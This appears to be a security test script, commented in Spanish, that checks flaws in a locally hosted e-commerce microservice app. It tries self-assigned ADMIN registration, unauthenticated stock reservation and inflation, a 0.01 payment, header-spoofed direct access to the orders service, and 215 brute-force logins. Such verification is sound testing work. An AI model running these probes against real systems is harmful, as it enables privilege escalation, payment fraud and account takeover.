const G = 'http://localhost:8000', rnd = Date.now();
const j = async (url, opt = {}) => { const r = await fetch(url, { ...opt, headers: { 'Content-Type': 'application/json', ...(opt.headers || {}) } }); let b = null; try { b = await r.json() } catch {} return { status: r.status, body: b } };
const out = {};
(async () => {
  // S1 registro con rol ADMIN
  const reg = await j(`${G}/api/auth/register`, { method: 'POST', body: JSON.stringify({ correo: `atacante${rnd}@x.com`, password: 'Prueba123!', rol: 'ADMIN' }) });
  out.S1_registro_rol_solicitado_ADMIN = { status: reg.status, rol_asignado: reg.body?.usuario?.rol };

  // Login de cliente legítimo
  const login = await j(`${G}/api/auth/login`, { method: 'POST', body: JSON.stringify({ correo: 'jd@nexo.com', password: 'password123' }) });
  const token = login.body?.token; const jdId = login.body?.usuario?.id_usuario;
  out.login_jd = { status: login.status, id: jdId ? 'ok' : null };

  // S2 inventario sin autenticación
  const before = await j(`${G}/api/catalog/products/aurora-headphones`);
  const stockKey = Object.keys(before.body || {}).find(k => /stock_disponible/.test(k)) || 'stock_disponible';
  const s0 = before.body?.[stockKey] ?? before.body?.producto?.[stockKey];
  const res = await j(`${G}/api/catalog/reserve-stock`, { method: 'POST', body: JSON.stringify({ items: [{ id_producto: 'aurora-headphones', cantidad: 5 }] }) });
  const mid = await j(`${G}/api/catalog/products/aurora-headphones`);
  const s1 = mid.body?.[stockKey] ?? mid.body?.producto?.[stockKey];
  const rel = await j(`${G}/api/catalog/release-stock`, { method: 'POST', body: JSON.stringify({ items: [{ id_producto: 'aurora-headphones', cantidad: 5 }] }) });
  const fin = await j(`${G}/api/catalog/products/aurora-headphones`);
  const s2 = fin.body?.[stockKey] ?? fin.body?.producto?.[stockKey];
  out.S2_reserve_sin_token = { status: res.status, stock_antes: s0, stock_despues_reservar: s1, release_status: rel.status, stock_final: s2 };
  // S2b: inflar stock con release-stock sin token
  const inflate = await j(`${G}/api/catalog/release-stock`, { method: 'POST', body: JSON.stringify({ items: [{ id_producto: 'aurora-headphones', cantidad: 1000 }] }) });
  const inf = await j(`${G}/api/catalog/products/aurora-headphones`);
  out.S2b_release_inflar = { status: inflate.status, stock_tras_inflar: inf.body?.[stockKey] ?? inf.body?.producto?.[stockKey] };
  // restaurar
  await j(`${G}/api/catalog/reserve-stock`, { method: 'POST', body: JSON.stringify({ items: [{ id_producto: 'aurora-headphones', cantidad: 1000 - 0 }] }) }).catch(()=>{});

  // S3 pago con monto arbitrario (ruta vía gateway con token válido)
  const pay = await j(`${G}/api/payments/process`, { method: 'POST', headers: { Authorization: `Bearer ${token}` }, body: JSON.stringify({ id_orden: `PRUEBA-S3-${rnd}`, id_cliente: jdId, monto: 0.01 }) });
  out.S3_pago_monto_arbitrario = { status: pay.status, body: pay.body && (pay.body.estado || pay.body.message || pay.body.error || JSON.stringify(pay.body).slice(0,120)), monto_enviado: 0.01 };

  // S4 acceso directo al microservicio de pedidos con cabecera x-user-id
  const direct = await j(`http://localhost:8004/api/orders`, { headers: { 'x-user-id': jdId } });
  out.S4_directo_8004_sin_JWT = { status: direct.status, pedidos_devueltos: Array.isArray(direct.body) ? direct.body.length : direct.body };
  const viaGw = await j(`${G}/api/orders`, { headers: {} });
  out.control_gateway_sin_token = { status: viaGw.status };

  // S7 fuerza bruta: 215 intentos de login con clave incorrecta
  const codes = {}; for (let i = 0; i < 215; i++) { const r = await j(`${G}/api/auth/login`, { method: 'POST', body: JSON.stringify({ correo: 'admin@nexo.com', password: 'mala' + i }) }); codes[r.status] = (codes[r.status] || 0) + 1; }
  out.S7_fuerza_bruta_codigos = codes;
  console.log(JSON.stringify(out, null, 2));
})();
